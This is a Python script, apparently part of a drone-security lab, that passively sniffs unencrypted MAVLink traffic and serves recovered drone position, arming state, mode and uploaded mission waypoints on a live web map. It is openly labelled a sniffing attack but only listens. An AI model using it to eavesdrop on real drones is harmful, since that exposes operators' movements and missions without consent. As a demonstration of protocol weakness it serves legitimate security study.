"""Passive live map viewer.

Joins the shared link and only LISTENS (it never transmits). Everything shown on the map is
recovered from unauthenticated, unencrypted MAVLink traffic, which is the Phase 2 sniffing attack.
Serves http://localhost:8000 (map) and /state (JSON).
"""
import json
import threading
import time
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from pymavlink import mavutil

COPTER_MODES = {0: "STABILIZE", 3: "AUTO", 4: "GUIDED", 5: "LOITER", 6: "RTL", 9: "LAND"}
HERE = Path(__file__).parent
state = {"pos": None, "track": [], "mode": None, "armed": False, "gps": None,
         "mission": {}, "wp_current": None, "log": [], "sources": {}, "msgs": 0, "signed": 0}
lock = threading.Lock()


def listen():
    link = mavutil.mavlink_connection("mcast:", dialect="ardupilotmega")
    while True:
        m = link.recv_match(blocking=True, timeout=1)
        if m is None or m.get_type() == "BAD_DATA":
            continue
        with lock:
            handle(m)


def handle(m):
    t, sid, cid = m.get_type(), m.get_srcSystem(), m.get_srcComponent()
    state["msgs"] += 1
    state["signed"] += bool(getattr(m, "_signed", False))
    key = f"{sid}:{cid}"
    state["sources"][key] = state["sources"].get(key, 0) + 1
    if sid == 1 and t == "GLOBAL_POSITION_INT" and m.lat:
        p = [m.lat / 1e7, m.lon / 1e7, round(m.relative_alt / 1000, 1),
             round((m.vx ** 2 + m.vy ** 2) ** .5 / 100, 1), round(m.hdg / 100) if m.hdg != 65535 else None]
        state["pos"] = p
        if not state["track"] or state["track"][-1][:2] != p[:2]:
            state["track"].append(p[:2])
            state["track"] = state["track"][-3000:]
    elif sid == 1 and cid == 1 and t == "HEARTBEAT":
        state["mode"] = COPTER_MODES.get(m.custom_mode, str(m.custom_mode))
        armed = bool(m.base_mode & mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED)
        if armed and not state["armed"]:
            state["track"] = []
        state["armed"] = armed
    elif sid == 1 and t == "GPS_RAW_INT":
        state["gps"] = {"fix": m.fix_type, "sats": m.satellites_visible}
    elif sid == 1 and t == "MISSION_CURRENT":
        state["wp_current"] = m.seq
    elif t == "MISSION_COUNT":  # a new upload is starting: forget the old plan
        state["mission"] = {}
    elif t == "MISSION_ITEM_INT" and m.x:  # sniffed from the GCS -> vehicle upload
        state["mission"][m.seq] = [m.x / 1e7, m.y / 1e7, m.z, m.command]
    elif t in ("STATUSTEXT", "COMMAND_LONG"):
        txt = m.text if t == "STATUSTEXT" else f"cmd {m.command} -> sys {m.target_system}"
        state["log"] = (state["log"] + [f"{time.strftime('%H:%M:%S')} [{key}] {txt}"])[-14:]


class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory=str(HERE), **kw)

    def do_GET(self):
        if self.path.startswith("/state"):
            with lock:
                body = json.dumps(state).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(body)
        else:
            super().do_GET()

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    threading.Thread(target=listen, daemon=True).start()
    print("viewer listening on the link; map at http://localhost:8000", flush=True)
    ThreadingHTTPServer(("0.0.0.0", 8000), Handler).serve_forever()
